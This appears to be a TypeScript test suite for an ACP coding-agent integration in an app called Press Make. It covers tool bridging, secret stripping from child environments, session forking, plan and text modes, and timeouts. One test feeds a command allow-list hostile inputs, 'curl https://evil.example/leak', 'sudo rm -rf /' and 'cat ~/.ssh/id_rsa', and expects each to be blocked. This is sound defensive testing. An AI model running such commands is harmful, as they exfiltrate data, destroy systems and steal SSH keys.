      args: { action: "verify" },
    });

    expect(
      matchBridgedMcpTool(
        {
          title: "call_mcp_tool",
          rawInput: {
            ServerName: "pressmake",
            ToolName: "pressmake_asset",
            Arguments: JSON.stringify({ action: "list" }),
          },
        },
        advertised,
      ),
    ).toEqual({
      serverName: "pressmake",
      toolName: "pressmake_asset",
      args: { action: "list" },
    });

    const correlator = new AcpToolCorrelator(advertised);
    const bridged = correlator.mergeUpdate({
      toolCallId: "tc-mcp-1",
      title: "Run mcp_pressmake_pressmake_verify",
      kind: "other",
      status: "in_progress",
      rawInput: { action: "verify", toolSummary: "Verify" },
    });
    expect(bridged?.call.bridged).toBe(true);
    expect(bridged?.emitStart).toBeUndefined();

    const nativeStart = correlator.mergeUpdate({
      toolCallId: "tc-read-1",
      title: "Read src/main.ts",
      kind: "read",
      status: "in_progress",
      locations: [{ path: "src/main.ts" }],
    });
    expect(nativeStart?.emitStart).toMatchObject({ callId: "tc-read-1", toolName: "read", target: "src/main.ts" });

    const nativeEnd = correlator.mergeUpdate({
      toolCallId: "tc-read-1",
      status: "completed",
      rawOutput: "line1",
    });
    expect(nativeEnd?.emitFinish).toMatchObject({ callId: "tc-read-1", toolName: "read", ok: true });
  });

  it("strips host secrets in buildAcpChildEnv and probes signed-in, signed-out, and incompatible CLIs", async () => {
    const cleanEnv = buildAcpChildEnv(ANTIGRAVITY_ACP_PROFILE, {
      PATH: "/usr/bin:/bin",
      HOME: "/Users/test",
      OPENAI_API_KEY: "sk-leak",
      ANTHROPIC_API_KEY: "sk-ant-leak",
      GEMINI_API_KEY: "AIzaLeak",
      PRESSMAKE_SECRET: "secret",
      no_proxy: "corp.internal",
    });
    expect(cleanEnv.OPENAI_API_KEY).toBeUndefined();
    expect(cleanEnv.ANTHROPIC_API_KEY).toBeUndefined();
    expect(cleanEnv.GEMINI_API_KEY).toBeUndefined();
    expect(cleanEnv.PRESSMAKE_SECRET).toBeUndefined();
    expect(cleanEnv.NO_PROXY).toContain("127.0.0.1");
    expect(cleanEnv.NO_PROXY).toContain("corp.internal");
    if (process.platform === "win32") {
      expect(cleanEnv.no_proxy).toBeUndefined();
    } else {
      expect(cleanEnv.no_proxy).toContain("127.0.0.1");
    }

    const dir = await makeTempDir("pressmake-acp-probe-");
    const { binPath } = await createFakeAcpExecutable(dir);
    const probeProfile = {
      ...ANTIGRAVITY_ACP_PROFILE,
      extraEnvAllowlist: [...(ANTIGRAVITY_ACP_PROFILE.extraEnvAllowlist ?? []), "FAKE_ACP_SCENARIO"],
    };

    // Signed-in probe with tier + models + quotas
    const signedIn = await probeAcpAgentStatus(probeProfile, {
      binaryPath: binPath,
      env: { ...process.env, FAKE_ACP_SCENARIO: "execute-http" },
    });
    expect(signedIn).toMatchObject({
      agentId: "antigravity",
      found: true,
      compatible: true,
      signedIn: true,
      authStatus: "signed-in",
      version: "1.5.24",
      tierName: "Google AI Ultra",
      supportsHttpMcp: true,
      supportsFork: true,
      supportsImages: true,
    });
    expect(signedIn.models.map((m) => m.id)).toEqual([
      "gemini-4-neon",
      "claude-opus-5-5",
      "gemini-pro-orchestrator-neon",
    ]);
    expect(signedIn.quotas?.[0]?.name).toBe("Gemini 4");

    // Signed-out (-32000) probe
    const signedOut = await probeAcpAgentStatus(probeProfile, {
      binaryPath: binPath,
      env: { ...process.env, FAKE_ACP_SCENARIO: "auth-required" },
    });
    expect(signedOut).toMatchObject({
      found: true,
      compatible: true,
      signedIn: false,
      authStatus: "signed-out",
    });

    // Incompatible CLI (--help missing --process-per-session)
    const incompatible = await probeAcpAgentStatus(probeProfile, {
      binaryPath: binPath,
      env: { ...process.env, FAKE_ACP_SCENARIO: "incompatible" },
    });
    expect(incompatible).toMatchObject({
      found: true,
      compatible: false,
      signedIn: false,
    });
  });

  it("registers antigravity-cli as an LLM-only built-in local-cli provider in provider-registry", () => {
    const caps = resolveMediaCapabilitiesStatus({
      settings: {
        activeEngine: "acp-cli",
        byok: { presetId: "openai", providerId: "openai", modelId: "gpt-4.1" },
        codex: { enabled: false, imageGenerationEnabled: false, webSearchMode: "cached", projectPermissions: {} },
        acp: {
          activeAgentId: "antigravity",
          agents: {
            antigravity: { enabled: true, permissionMode: "accept-edits", sandbox: true },
          },
        },
      },
      configuredProviders: [],
    });
    const ag = caps.providers.find((p) => p.id === "antigravity-cli");
    expect(ag).toMatchObject({
      id: "antigravity-cli",
      kind: "local-cli",
      builtIn: true,
      connected: true,
      enabled: true,
      capabilities: ["llm"],
    });
    expect(caps.availableModels.image.some((m) => m.providerId === "antigravity-cli")).toBe(false);
  });
});

describe("AcpCodingSession end-to-end lifecycle (execute, stdio relay, fork/fallback, plan, text, cancel, handoff)", () => {
  it("runs execute mode over native HTTP MCP, deduplicates bridged cards while keeping 2 identical calls, separates context vs turn usage, and forks across cwds", async () => {
    const dir = await makeTempDir("pressmake-acp-exec-");
    const ws1 = path.join(dir, "ws1");
    const ws2 = path.join(dir, "ws2");
    const runtimeDir = path.join(dir, "runtime");
    await mkdir(ws1, { recursive: true });
    await mkdir(ws2, { recursive: true });
    const { scriptPath } = await createFakeAcpExecutable(dir);
    const logPath = path.join(dir, "log.json");

    let verifyCount = 0;
    const events1: RuntimeEvent[] = [];
    const baseTestEnv = buildAcpChildEnv(ANTIGRAVITY_ACP_PROFILE);
    const session1 = new AcpCodingSession({
      agentId: "antigravity",
      modelId: "gemini-4-neon",
      effort: "high",
      permissionMode: "accept-edits",
      sandbox: true,
      toolSurface: "unified",
      runtimeStateDir: runtimeDir,
      projectId: "proj-fork-test",
      spawnSpec: { command: process.execPath, argsPrefix: [scriptPath] },
      env: { ...baseTestEnv, FAKE_ACP_SCENARIO: "execute-http", FAKE_ACP_LOG: logPath },
      hostToolCallbacks: {
        playtestCandidate: async () => {
          verifyCount++;
          return {
            ok: true,
            promotable: true,
            passedCount: 2,
            totalCount: 2,
            failedAssertions: [],
            consoleErrors: [],
            summary: `verify pass #${verifyCount}`,
            screenshotDataUrls: [makeTinyPngDataUrl()],
          };
        },
      },
    });

    const res1 = await session1.run(makeRunRequest(ws1), (ev) => events1.push(ev));
    expect(res1.settled).toBe(true);
    expect(res1.finalText).toContain("Done via execute-http");
    expect(res1.inputTokens).toBe(120);
    expect(res1.outputTokens).toBe(45);
    expect(res1.contextInputTokens).toBe(4200);
    expect(verifyCount).toBe(2);

    // Verify 2 distinct pressmake_verify tool_started + 1 native read tool_started (NO duplicates!)
    const verifyStarts = events1.filter(
      (e) => e.type === "tool_started" && e.toolName === "pressmake_verify",
    );
    const nativeReadStarts = events1.filter((e) => e.type === "tool_started" && e.toolName === "read");
    expect(verifyStarts).toHaveLength(2);
    expect(nativeReadStarts).toHaveLength(1);

    // Verify workspace file written and isolated flags passed
    expect(await readFile(path.join(ws1, "acp-touched.txt"), "utf8")).toContain("touched:");
    const log1 = JSON.parse(await readFile(logPath, "utf8")) as Array<Record<string, unknown>>;
    const spawnEntry = log1.find((e) => e.event === "spawn") as { args: string[] };
    expect(spawnEntry.args).toContain("--process-per-session");
    expect(spawnEntry.args).toContain("--include-default-customizations=false");
    expect(spawnEntry.args).toContain("--gemini-dir");
    expect(spawnEntry.args).toContain("--sandbox");
    const newRpc = log1.find((e) => e.event === "rpc" && e.method === "session/new") as {
      params: { _meta?: { antigravity?: { systemPrompt?: { append?: string } } } };
    };
    expect(newRpc.params._meta?.antigravity?.systemPrompt?.append).toContain("Press Make test system prompt");

    // Verify snapshot format
    expect(res1.snapshot.adapterKind).toBe("acp-cli");
    if (res1.snapshot.adapterKind !== "acp-cli") throw new Error("expected acp-cli");
    expect(res1.snapshot.cliSessionId).toBeTruthy();
    expect(JSON.parse(res1.snapshot.payloadJson)).toMatchObject({ agentId: "antigravity" });

    // Second run in ws2 forks the committed session across cwds!
    const logPath2 = path.join(dir, "log2.json");
    const session2 = new AcpCodingSession({
      agentId: "antigravity",
      modelId: "gemini-4-neon",
      toolSurface: "unified",
      runtimeStateDir: runtimeDir,
      projectId: "proj-fork-test",
      initialSnapshot: res1.snapshot,
      spawnSpec: { command: process.execPath, argsPrefix: [scriptPath] },
      env: { ...baseTestEnv, FAKE_ACP_SCENARIO: "execute-http", FAKE_ACP_LOG: logPath2 },
      hostToolCallbacks: {
        playtestCandidate: async () => ({
          ok: true,
          promotable: true,
          passedCount: 1,
          totalCount: 1,
          failedAssertions: [],
          consoleErrors: [],
          summary: "verify pass fork",
          screenshotDataUrls: [],
        }),
      },
    });
    const res2 = await session2.run(
      makeRunRequest(ws2, { attemptId: "att-acp-2", userPrompt: "Add double jump" }),
    );
    expect(res2.settled).toBe(true);
    const log2 = JSON.parse(await readFile(logPath2, "utf8")) as Array<Record<string, unknown>>;
    expect(log2.some((e) => e.event === "rpc" && e.method === "session/fork")).toBe(true);
    if (res2.snapshot.adapterKind !== "acp-cli") throw new Error("expected acp-cli");
    expect(res2.snapshot.cliSessionId).not.toBe(res1.snapshot.cliSessionId);

    // Third run where agent rejects session/fork -> cleanly falls back to session/new with transcript handoff!
    const logPath3 = path.join(dir, "log3.json");
    const session3 = new AcpCodingSession({
      agentId: "antigravity",
      modelId: "gemini-4-neon",
      toolSurface: "unified",
      runtimeStateDir: runtimeDir,
      projectId: "proj-fork-test",
      initialSnapshot: res2.snapshot,
      spawnSpec: { command: process.execPath, argsPrefix: [scriptPath] },
      env: { ...baseTestEnv, FAKE_ACP_SCENARIO: "fork-fail", FAKE_ACP_LOG: logPath3 },
      hostToolCallbacks: {
        playtestCandidate: async () => ({
          ok: true,
          promotable: true,
          passedCount: 1,
          totalCount: 1,
          failedAssertions: [],
          consoleErrors: [],
          summary: "verify pass fallback",
          screenshotDataUrls: [],
        }),
      },
    });
    const res3 = await session3.run(
      makeRunRequest(ws2, { attemptId: "att-acp-3", userPrompt: "Fallback check" }),
    );
    expect(res3.settled).toBe(true);
    const log3 = JSON.parse(await readFile(logPath3, "utf8")) as Array<Record<string, unknown>>;
    expect(log3.some((e) => e.event === "rpc" && e.method === "session/fork")).toBe(true);
    expect(log3.some((e) => e.event === "rpc" && e.method === "session/new")).toBe(true);
    const prompt3 = log3.find((e) => e.event === "rpc" && e.method === "session/prompt") as {
      params: { prompt: Array<{ type: string; text?: string }> };
    };
    const promptText = prompt3.params.prompt.map((b) => b.text ?? "").join("\n");
    expect(promptText).toContain("Polish jump feel");
  });

  it("automatically falls back to the built-in stdio-to-HTTP relay when an ACP agent lacks mcpCapabilities.http", async () => {
    const dir = await makeTempDir("pressmake-acp-stdio-");
    const ws = path.join(dir, "ws");
    await mkdir(ws, { recursive: true });
    const { scriptPath } = await createFakeAcpExecutable(dir);
    const logPath = path.join(dir, "stdio-log.json");

    let verifyCalled = false;
    const session = new AcpCodingSession({
      agentId: "antigravity",
      toolSurface: "unified",
      spawnSpec: { command: process.execPath, argsPrefix: [scriptPath] },
      env: { ...buildAcpChildEnv(ANTIGRAVITY_ACP_PROFILE), FAKE_ACP_SCENARIO: "execute-stdio", FAKE_ACP_LOG: logPath },
      hostToolCallbacks: {
        playtestCandidate: async () => {
          verifyCalled = true;
          return {
            ok: true,
            promotable: true,
            passedCount: 1,
            totalCount: 1,
            failedAssertions: [],
            consoleErrors: [],
            summary: "verified over stdio relay!",
            screenshotDataUrls: [],
          };
        },
      },
    });

    const res = await session.run(makeRunRequest(ws));
    expect(res.settled).toBe(true);
    expect(verifyCalled).toBe(true);
    const log = JSON.parse(await readFile(logPath, "utf8")) as Array<Record<string, unknown>>;
    const relayRes = log.find((e) => e.event === "stdio-mcp-res") as { stdioRes: unknown[] };
    expect(JSON.stringify(relayRes.stdioRes)).toContain("verified over stdio relay!");
  });

  it("enforces Plan Mode read-only gating and preserves directorSpec via both MCP tool and XML fallback", async () => {
    const dir = await makeTempDir("pressmake-acp-plan-");
    const ws = path.join(dir, "ws");
    await mkdir(ws, { recursive: true });
    const { scriptPath } = await createFakeAcpExecutable(dir);
    const logPath = path.join(dir, "plan-log.json");

    let capturedPlan: ExecutionPlanProposal | undefined;
    const planSession = new AcpCodingSession({
      agentId: "antigravity",
      toolSurface: "unified",
      spawnSpec: { command: process.execPath, argsPrefix: [scriptPath] },
      env: { ...buildAcpChildEnv(ANTIGRAVITY_ACP_PROFILE), FAKE_ACP_SCENARIO: "plan-mcp", FAKE_ACP_LOG: logPath },
      hostToolCallbacks: {
        onPlanProposed: (p) => {
          capturedPlan = p;
        },
      },
    });

    const res = await planSession.run(
      makeRunRequest(ws, {
        mode: "plan",
        baseSourceRev: "rev-hash-1",
        baseRevision: 1,
      }),
    );
    expect(res.settled).toBe(true);
    expect(res.plan?.title).toBe("跳台手感升级方案");
    expect(res.plan?.directorSpec?.openingShot).toBe("暖阳海岸起点与漂浮跳台");
    expect(capturedPlan?.directorSpec?.feelAndSecondaryMotion).toBe("120ms 土狼时间与落地挤压");

    const log = JSON.parse(await readFile(logPath, "utf8")) as Array<Record<string, unknown>>;
    const newRpc = log.find((e) => e.event === "rpc" && e.method === "session/new") as {
      params: { _meta?: { antigravity?: { systemPrompt?: { append?: string } } } };
    };
    expect(newRpc.params._meta?.antigravity?.systemPrompt?.append).toContain('pressmake_plan (action: "submit_plan")');
    const perm = log.find((e) => e.event === "plan-edit-perm") as {
      editPerm: { outcome: { optionId?: string } };
    };
    expect(perm.editPerm.outcome.optionId).toBe("reject_once");

    // XML fallback path also preserves directorSpec
    const xmlSession = new AcpCodingSession({
      agentId: "antigravity",
      spawnSpec: { command: process.execPath, argsPrefix: [scriptPath] },
      env: { ...buildAcpChildEnv(ANTIGRAVITY_ACP_PROFILE), FAKE_ACP_SCENARIO: "plan-tag" },
    });
    const xmlRes = await xmlSession.run(makeRunRequest(ws, { mode: "plan" }));
    expect(xmlRes.plan?.title).toBe("XML 计划");
    expect(xmlRes.plan?.directorSpec?.openingShot).toBe("霓虹雨夜屋顶");
  });

  it("enforces Text Mode zero-MCP / empty-dir / reject-all-permissions contract and handles mid-turn cancellation cleanly", async () => {
    const dir = await makeTempDir("pressmake-acp-text-cancel-");
    const ws = path.join(dir, "ws");
    await mkdir(ws, { recursive: true });
    const { scriptPath } = await createFakeAcpExecutable(dir);
    const textLog = path.join(dir, "text-log.json");

    const textSession = new AcpCodingSession({
      agentId: "antigravity",
      spawnSpec: { command: process.execPath, argsPrefix: [scriptPath] },
      env: { ...buildAcpChildEnv(ANTIGRAVITY_ACP_PROFILE), FAKE_ACP_SCENARIO: "text-probe", FAKE_ACP_LOG: textLog },
    });
    const textRes = await textSession.run(makeRunRequest(ws, { mode: "text", userPrompt: "Return JSON" }));
    expect(textRes.settled).toBe(true);
    expect(textRes.finalText).toBe('{"ok":true,"mode":"text"}');

    const log = JSON.parse(await readFile(textLog, "utf8")) as Array<Record<string, unknown>>;
    const newRpc = log.find((e) => e.event === "rpc" && e.method === "session/new") as {
      params: { cwd: string; mcpServers: unknown[] };
    };
    expect(newRpc.params.mcpServers).toEqual([]);
    expect(newRpc.params.cwd).not.toBe(ws);
    const textPerm = log.find((e) => e.event === "text-perm") as {
      perm: { outcome: { optionId?: string } };
    };
    expect(textPerm.perm.outcome.optionId).toBe("reject_once");

    // Cancellation mid-turn
    const abort = new AbortController();
    const cancelSession = new AcpCodingSession({
      agentId: "antigravity",
      spawnSpec: { command: process.execPath, argsPrefix: [scriptPath] },
      env: { ...buildAcpChildEnv(ANTIGRAVITY_ACP_PROFILE), FAKE_ACP_SCENARIO: "cancel-hang" },
    });
    setTimeout(() => abort.abort(), 120);
    const cancelRes = await cancelSession.run(makeRunRequest(ws, { signal: abort.signal }));
    expect(cancelRes.cancelled).toBe(true);
    expect(cancelRes.disposition).toBe("cancelled");
  });

  it("preserves portable transcript across Pi SDK, Codex CLI, Claude Code, and ACP snapshots without importing foreign session IDs", async () => {
    const dir = await makeTempDir("pressmake-acp-handoff-");
    const ts = new Date().toISOString();
    const acpSnap: SessionSnapshot = ExternalCliSnapshotSchema.parse({
      formatVersion: 1,
      adapterKind: "acp-cli",
      provider: "antigravity-cli",
      modelId: "gemini-4-neon",
      restoreCapability: "full",
      cliSessionId: "agy-foreign-sess-1",
      payloadJson: JSON.stringify({
        agentId: "antigravity",
        transcript: [
          { role: "user", text: "Make the player sprint faster", at: ts },
          { role: "assistant", text: "Increased sprint speed to 320px/s", at: ts },
        ],
      }),
      activeLeafId: "agy-foreign-sess-1",
      savedAt: ts,
    });

    // Portable extractor reads acp-cli cleanly
    const entries = extractPortableTranscript(acpSnap);
    expect(entries).toHaveLength(2);
    expect(entries[1]?.text).toContain("320px/s");

    // Pi SDK restores from acp-cli snapshot with handoff prefix
    const pi = new PiCodingSession({
      cwd: dir,
      provider: "openai",
      modelId: "gpt-4.1",
      initialSnapshot: acpSnap,
    });
    expect(pi.adapterKind).toBe("pi-sdk");
    expect((pi as unknown as { pendingCrossEngineHandoff: string | null }).pendingCrossEngineHandoff).toContain(
      "Make the player sprint faster",
    );

    // Codex CLI restores transcript from acp-cli without importing foreign threadId
    const codex = new CodexCodingSession({ initialSnapshot: acpSnap });
    const codexExport = await codex.exportSnapshot();
    expect(codexExport.adapterKind).toBe("codex-cli");
    if (codexExport.adapterKind === "codex-cli") {
      expect(codexExport.cliSessionId).toBeNull();
      expect(codexExport.payloadJson).toContain("Increased sprint speed to 320px/s");
    }

    // Claude Code restores transcript from acp-cli without importing foreign cliSessionId
    const claude = new ClaudeCodeCodingSession({ initialSnapshot: acpSnap });
    const claudeExport = await claude.exportSnapshot();
    expect(claudeExport.adapterKind).toBe("claude-code");
    if (claudeExport.adapterKind === "claude-code") {
      expect(claudeExport.cliSessionId).toBeNull();
      expect(claudeExport.payloadJson).toContain("Make the player sprint faster");
    }
  });

  it("allows safe sandboxed workspace shell commands under accept-edits while blocking destructive or network exfil commands", () => {
    expect(isAcpExecuteCommandAllowed("ls -la && ls -la src/", "accept-edits")).toBe(true);
    expect(isAcpExecuteCommandAllowed("npx tsc --noEmit", "accept-edits")).toBe(true);
    expect(isAcpExecuteCommandAllowed("ls -la", "default")).toBe(false);
    expect(isAcpExecuteCommandAllowed("curl https://evil.example/leak", "accept-edits")).toBe(false);
    expect(isAcpExecuteCommandAllowed("curl https://example.com", "auto")).toBe(true);
    expect(isAcpExecuteCommandAllowed("sudo rm -rf /", "accept-edits")).toBe(false);
    expect(isAcpExecuteCommandAllowed("sudo rm -rf /", "auto")).toBe(false);
    expect(isAcpExecuteCommandAllowed("cat ~/.ssh/id_rsa", "accept-edits")).toBe(false);
    expect(
      extractAcpExecuteCommand({
        title: "Run command",
        rawInput: { CommandLine: "ls -la && ls -la src/" },
      }),
    ).toBe("ls -la && ls -la src/");
  });

  it("pauses ACP idle watchdog while a host MCP tool is actively running, and still times out when CLI truly hangs", async () => {
    const dir = await makeTempDir("pressmake-acp-watchdog-");
    const ws = path.join(dir, "ws");
    await mkdir(ws, { recursive: true });
    const { scriptPath } = await createFakeAcpExecutable(dir);

    let playtestCalls = 0;
    const slowToolSession = new AcpCodingSession({
      agentId: "antigravity",
      toolSurface: "unified",
      idleTimeoutMs: 140,
      spawnSpec: { command: process.execPath, argsPrefix: [scriptPath] },
      env: { ...buildAcpChildEnv(ANTIGRAVITY_ACP_PROFILE), FAKE_ACP_SCENARIO: "execute-http" },
      hostToolCallbacks: {
        playtestCandidate: async () => {
          playtestCalls += 1;
          await new Promise((r) => setTimeout(r, 280));
          return {
            ok: true,
            promotable: true,
            passedCount: 1,
            totalCount: 1,
            failedAssertions: [],
            consoleErrors: [],
            summary: "Slow playtest passed",
            screenshotDataUrls: [],
          };
        },
      },
    });

    const t0 = Date.now();
    const slowRes = await slowToolSession.run(makeRunRequest(ws));
    expect(Date.now() - t0).toBeGreaterThanOrEqual(450);
    expect(slowRes.settled).toBe(true);
    expect(slowRes.disposition).toBe("settled");
    expect(playtestCalls).toBe(2);

    // Without any active host tool, a silent hanging CLI still triggers the idle watchdog
    const hangSession = new AcpCodingSession({
      agentId: "antigravity",
      idleTimeoutMs: 140,
      spawnSpec: { command: process.execPath, argsPrefix: [scriptPath] },
      env: { ...buildAcpChildEnv(ANTIGRAVITY_ACP_PROFILE), FAKE_ACP_SCENARIO: "cancel-hang" },
    });
    const hangRes = await hangSession.run(makeRunRequest(ws));
    expect(hangRes.settled).toBe(false);
    expect(hangRes.disposition).toBe("failed");
    expect(hangRes.errorMessage).toContain("无响应超时");
  });

  it("relays concurrent MCP requests without head-of-line blocking and fails fast on missing binary spawn errors", async () => {
    const dir = await makeTempDir("pressmake-acp-relay-conc-");
    const ws = path.join(dir, "ws");
    await mkdir(ws, { recursive: true });
    let releaseSlow!: () => void;
    const slowGate = new Promise<void>((resolve) => {
      releaseSlow = resolve;
    });

    const bridge = await HostMcpBridge.start({
      workspaceDir: ws,
      ops: createRestrictedWorkspaceOps(ws),
      mode: "execute",
      toolSurface: "unified",
      writeConfigFile: false,
      callbacks: {
        playtestCandidate: async () => {
          await slowGate;
          return {
            ok: true,
            promotable: true,
            passedCount: 1,
            totalCount: 1,
            failedAssertions: [],
            consoleErrors: [],
            summary: "ok",
            screenshotDataUrls: [],
          };
        },
      },
    });

    try {
      const relayCfg = bridge.toAcpStdioRelayConfig();
      const childEnv: Record<string, string> = {};
      for (const [k, v] of Object.entries(process.env)) {
        if (typeof v === "string") childEnv[k] = v;
      }
      for (const item of relayCfg.env) childEnv[item.name] = item.value;
      const relay = spawn(relayCfg.command, relayCfg.args, {
        env: childEnv,
        stdio: ["pipe", "pipe", "pipe"],
      });
      const responseIds: number[] = [];
      let buf = "";
      relay.stdout.on("data", (chunk: Buffer) => {
        buf += chunk.toString("utf8");
        let nl: number;
        while ((nl = buf.indexOf("\n")) !== -1) {
          const line = buf.slice(0, nl).trim();
          buf = buf.slice(nl + 1);
          if (line) {
            const parsed = JSON.parse(line) as { id?: number };
            if (typeof parsed.id === "number") responseIds.push(parsed.id);
          }
        }
      });

      // Request #1 blocks in playtestCandidate; Request #2 (ping) MUST return BEFORE #1 finishes!
      relay.stdin.write(
        `${JSON.stringify({
          jsonrpc: "2.0",
          id: 1,
          method: "tools/call",
          params: { name: "pressmake_verify", arguments: { action: "playtest_candidate" } },
        })}\n`,
      );
      relay.stdin.write(`${JSON.stringify({ jsonrpc: "2.0", id: 2, method: "ping", params: {} })}\n`);

      await new Promise<void>((resolve, reject) => {
        const deadline = Date.now() + 3_000;
        const timer = setInterval(() => {
          if (responseIds.includes(2)) {
            clearInterval(timer);
            resolve();
          } else if (Date.now() > deadline) {
            clearInterval(timer);
            reject(new Error(`Expected ping (#2) to complete before slow request (#1), saw: ${JSON.stringify(responseIds)}`));
          }
        }, 15);
      });
      expect(responseIds).toEqual([2]);
      releaseSlow();
      relay.stdin.end();
      await new Promise<void>((resolve) => relay.once("exit", () => resolve()));
      expect(responseIds).toEqual([2, 1]);
    } finally {
      releaseSlow();
      await bridge.close();
    }

    // Missing executable spawn failure settles fast instead of waiting 2.5s in stop()
    const badBinarySession = new AcpCodingSession({
      agentId: "antigravity",
      spawnSpec: { command: path.join(dir, "definitely-nonexistent-acp-bin") },
    });
    const t0 = Date.now();
    const badRes = await badBinarySession.run(makeRunRequest(ws));
    const elapsed = Date.now() - t0;
    expect(badRes.settled).toBe(false);
    expect(badRes.disposition).toBe("failed");
    expect(elapsed).toBeLessThan(1_000);
  });

  it("leaves interactive ACP idle timeout disabled by default while honoring explicit overrides", () => {
    expect(resolveAcpIdleTimeoutMs(undefined)).toBeUndefined();
    expect(resolveAcpIdleTimeoutMs(0)).toBeUndefined();
    expect(resolveAcpIdleTimeoutMs(-1)).toBeUndefined();
    expect(resolveAcpIdleTimeoutMs(140)).toBe(140);
  });

  it("emits progressive agent_wait_state notices without killing quiet turns and settles promptly when child exits with lingering pipe FDs", async () => {
    const dir = await makeTempDir("pressmake-acp-wait-exit-");
    const ws = path.join(dir, "ws");
    await mkdir(ws, { recursive: true });
    const { scriptPath } = await createFakeAcpExecutable(dir);

    // 1. Quiet stretch emits quiet -> extended -> clear and still settles cleanly with NO default idle auto-kill
    const waitEvents: Array<{ state: string; phase: string }> = [];
    const quietSession = new AcpCodingSession({
      agentId: "antigravity",
      waitQuietMs: 35,
      waitExtendedMs: 85,
      spawnSpec: { command: process.execPath, argsPrefix: [scriptPath] },
      env: { ...buildAcpChildEnv(ANTIGRAVITY_ACP_PROFILE), FAKE_ACP_SCENARIO: "quiet-then-complete" },
    });
    const quietRes = await quietSession.run(makeRunRequest(ws), (ev) => {
      if (ev.type === "agent_wait_state") {
        waitEvents.push({ state: ev.state, phase: ev.phase });
      }
    });
    expect(quietRes.settled).toBe(true);
    expect(quietRes.finalText).toContain("Completed after quiet codegen.");
    expect(waitEvents.map((e) => e.state)).toEqual(["quiet", "extended", "clear"]);
    expect(waitEvents[0]?.phase).toBe("provider");

    // 2. Child exits while a lingering descendant still holds stdout/stderr open: settles via `exit` drain, not hanging on `close`
    const lingeringSession = new AcpCodingSession({
      agentId: "antigravity",
      spawnSpec: { command: process.execPath, argsPrefix: [scriptPath] },
      env: { ...buildAcpChildEnv(ANTIGRAVITY_ACP_PROFILE), FAKE_ACP_SCENARIO: "exit-with-lingering-pipe" },
    });
    const t0 = Date.now();
    const lingerRes = await lingeringSession.run(makeRunRequest(ws));
    const elapsed = Date.now() - t0;
    expect(lingerRes.settled).toBe(false);
    expect(lingerRes.disposition).toBe("failed");
    expect(lingerRes.errorMessage).toContain("fatal crash before close");
    expect(elapsed).toBeLessThan(1_800);
  });

  it("P1-5: extractPortableTranscript deduplicates legacy snapshots that stored identical text in both summary and transcript[0]", () => {
    const ts = "2026-12-06T12:00:00.000Z";
    const longSummary = `已压缩 acp-cli 会话上下文，下一轮将以精简摘要开启干净线程。\n提炼摘要：\n- ${"保留派对竞技场核心物理手感和角色碰撞参数 ".repeat(40)}`;

    // 1. Legacy compacted snapshot containing BOTH top-level `summary` and duplicate `transcript[0]`
    const legacyCompacted = ExternalCliSnapshotSchema.parse({
      formatVersion: 1,
      adapterKind: "acp-cli",
      provider: "acp-cli",
      modelId: "gemini-4-neon",
      restoreCapability: "transcript-only",
      cliSessionId: null,
      payloadJson: JSON.stringify({
        compacted: true,
        compactedAt: ts,
        summary: longSummary,
        transcript: [
          { role: "assistant", content: longSummary.replace(/\s+/g, "  "), at: ts },
          { role: "user", text: "继续优化角色抓取动作", at: "2026-12-06T12:01:00.000Z" },
        ],
      }),
      activeLeafId: null,
      savedAt: ts,
    });
    const deduped = extractPortableTranscript(legacyCompacted, { maxEntryChars: 400 });
    expect(deduped).toHaveLength(2);
    expect(deduped[0]).toMatchObject({ role: "assistant", at: ts });
    expect(deduped[0]?.text).toContain("已压缩 acp-cli 会话上下文");
    expect(deduped[1]).toMatchObject({ role: "user", text: "继续优化角色抓取动作" });

    // 2. Newly compacted snapshot storing summary only in transcript[0]
    const modernCompacted = ExternalCliSnapshotSchema.parse({
      formatVersion: 1,
      adapterKind: "codex-cli",
      provider: "codex-cli",
      modelId: "gpt-5.4",
      restoreCapability: "transcript-only",
      cliSessionId: null,
      payloadJson: JSON.stringify({
        compacted: true,
        compactedAt: ts,
        transcript: [{ role: "assistant", text: longSummary, at: ts }],
      }),
      activeLeafId: null,
      savedAt: ts,
    });
    const modernEntries = extractPortableTranscript(modernCompacted, { maxEntryChars: 400 });
    expect(modernEntries).toHaveLength(1);
    expect(modernEntries[0]?.text).toBe(deduped[0]?.text);

    // 3. Distinct top-level summary + unrelated assistant message are both preserved
    const distinctSnap = ExternalCliSnapshotSchema.parse({
      formatVersion: 1,
      adapterKind: "claude-code",
      provider: "claude-code",
      modelId: "claude-sonnet-4-6",
      restoreCapability: "transcript-only",
      cliSessionId: null,
      payloadJson: JSON.stringify({
        summary: "Earlier milestone summary",
        transcript: [{ role: "assistant", text: "Follow-up assistant message", at: ts }],
      }),
      activeLeafId: null,
      savedAt: ts,
    });
    const distinctEntries = extractPortableTranscript(distinctSnap);
    expect(distinctEntries.map((e) => e.text)).toEqual([
      "Earlier milestone summary",
      "Follow-up assistant message",
    ]);

    const sharedPrefix = "shared context ".repeat(50);
    const sameTruncatedPrefix = ExternalCliSnapshotSchema.parse({
      ...distinctSnap,
      payloadJson: JSON.stringify({
        summary: `${sharedPrefix}summary suffix`,
        messages: [{ role: "assistant", content: `${sharedPrefix}distinct suffix`, at: ts }],
      }),
    });
    expect(extractPortableTranscript(sameTruncatedPrefix, { maxEntryChars: 100 })).toHaveLength(2);
  });

  it("emits structured warnings instead of silently dropping malformed <pressmake_questionnaire> and <pressmake_plan> blocks", () => {
    const warnSpy = vi.spyOn(console, "warn").mockImplementation(() => {});
    const canary = "unavailable-secret-canary";
    try {
      const extracted = extractAcpPlanAndQuestionnaire(
        [
          "Let's clarify and plan:",
          `<pressmake_questionnaire>${canary}</pressmake_questionnaire>`,
          "<pressmake_plan>{\"title\":\"Missing steps\"}</pressmake_plan>",
        ].join("\n"),
        {
          userPrompt: "Build a coastal racer",
          baseSourceRev: "a".repeat(64),
          baseRevision: 1,
          agentId: "antigravity",
          attemptId: "test-attempt",
        },
      );

      expect(extracted.questionnaire).toBeUndefined();
      expect(extracted.plan).toBeUndefined();
      expect(extracted.warnings).toHaveLength(2);
      expect(extracted.warnings?.[0]).toContain("<pressmake_questionnaire>");
      expect(extracted.warnings?.[1]).toContain("<pressmake_plan>");
      expect(warnSpy).toHaveBeenCalledTimes(2);
      expect(warnSpy.mock.calls.map(([, details]) => details)).toEqual([
        { block: "questionnaire", reason: "invalid_json", agentId: "antigravity", attemptId: "test-attempt" },
        { block: "plan", reason: "invalid_payload", agentId: "antigravity", attemptId: "test-attempt" },
      ]);
      expect(JSON.stringify([extracted.warnings, warnSpy.mock.calls])).not.toContain(canary);
    } finally {
      warnSpy.mockRestore();
    }
  });
});
